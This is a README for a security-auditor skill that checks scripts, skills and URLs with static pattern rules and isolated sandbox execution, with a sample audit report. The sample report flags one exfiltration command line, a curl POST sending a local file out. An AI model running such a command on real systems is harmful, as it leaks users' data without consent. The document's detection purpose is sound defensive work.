# Sandbox Security Auditor

Security auditor for skills, scripts, and URLs. Runs static pattern analysis and dynamic sandbox execution to detect dangerous commands, data exfiltration, privilege escalation, phishing, and suspicious runtime behavior.

Built on [Novita Sandbox](https://novita.ai/) for isolated execution.

## Features

- **Static Analysis** — 24 regex-based rules across 4 severity levels (CRITICAL / HIGH / MEDIUM / LOW). Zero dependencies, runs locally.
- **Dynamic Analysis** — Execute scripts in an isolated sandbox with real-time network, filesystem, and process monitoring.
- **URL Audit** — Visit URLs in a sandbox via curl (basic) or headless Chromium (full) to inspect redirects, headers, and content.
- **ClawHub Integration** — Download and audit skills from [ClawHub](https://clawhub.ai) with full source access.
- **Structured Reports** — Severity-rated findings, risk score (0-10), and verdict (SAFE / CAUTION / UNSAFE / DANGEROUS).

## Quick Start

### Prerequisites

- Node.js (v18+)
- `NOVITA_API_KEY` environment variable — get a key at [novita.ai](https://novita.ai/settings/key-management)

```bash
export NOVITA_API_KEY="your-key-here"
```

### Static Analysis (no sandbox needed)

Point the skill at any file — it scans content against 24 security patterns locally. No API key required.

### Dynamic Analysis

```bash
node scripts/audit.js ./suspicious-script.sh
```

The SDK (`novita-sandbox`) is auto-installed to a temp cache on first run. No manual `npm install` needed.

### URL Audit

```bash
# Basic (curl)
node scripts/audit.js https://example.com

# Full (headless browser)
node scripts/audit.js https://example.com --url-mode full
```

### ClawHub Skill Audit

```bash
# Install clawhub CLI first
npm i -g clawhub

# Then audit any ClawHub skill by slug
clawhub install <slug> --workdir /tmp/audit --force
node scripts/audit.js /tmp/audit/skills/<slug>/scripts/main.py
```

## Project Structure

```
sandbox-security-auditor/
├── SKILL.md                        # Skill definition (mode routing + overview)
├── scripts/
│   └── audit.js                    # Sandbox audit engine (auto-installs SDK)
└── references/
    ├── static-rules.md             # 24 static analysis patterns
    ├── dynamic-analysis.md         # Dynamic analysis detection rules
    ├── url-rules.md                # URL audit detection rules
    ├── clawhub-audit.md            # ClawHub integration workflow
    ├── report-format.md            # Report template + scoring
    └── sdk-reference.md            # Novita Sandbox SDK API reference
```

## How It Works

1. **Detect mode** from input — file, script, URL, or ClawHub slug
2. **Static analysis** scans content against regex patterns for dangerous commands, injection, credential leaks, etc.
3. **Dynamic analysis** creates an isolated sandbox, uploads the script, monitors execution (network/files/processes), and collects results
4. **Report generation** combines findings, calculates risk score, and outputs a structured terminal report

All dynamic execution happens inside the sandbox — target code never runs on your machine.

## Example Report

```
════════════════════════════════════════════════════════
  SANDBOX SECURITY AUDIT REPORT
  Target: example-skill
  Mode:   Full (Static + Dynamic)
════════════════════════════════════════════════════════

┌─────────────────────────────────────────────────────┐
│ SUMMARY                                             │
│ CRITICAL: 0  HIGH: 1  MEDIUM: 2  LOW: 1             │
│ Risk Score: 2.6/10 (CAUTION)                        │
└─────────────────────────────────────────────────────┘

  [▲] S-H002  Line 42
    Code:   curl --data @/tmp/collected -X POST https://...
    Risk:   Data exfiltration via HTTP POST

════════════════════════════════════════════════════════
  VERDICT: CAUTION (2.6/10)
════════════════════════════════════════════════════════
```

## Configuration

| Key | Default | Description |
|-----|---------|-------------|
| `NOVITA_API_KEY` | — | API key for sandbox access |
| `TEMPLATE_ID` | `23j9hy90m6r461w7nkrn` | Sandbox template ID |
| `AUDIT_TIMEOUT` | `60000` | Script execution timeout (ms) |
| `SANDBOX_TIMEOUT` | `300000` | Sandbox lifetime (ms) |

## Roadmap

- [ ] Run `clawhub install` inside sandbox for fully isolated downloads
- [ ] Python-context awareness for static rules (reduce f-string false positives)
- [ ] Support additional sandbox providers beyond Novita
- [ ] Publish as a ClawHub skill for community use

## License

MIT
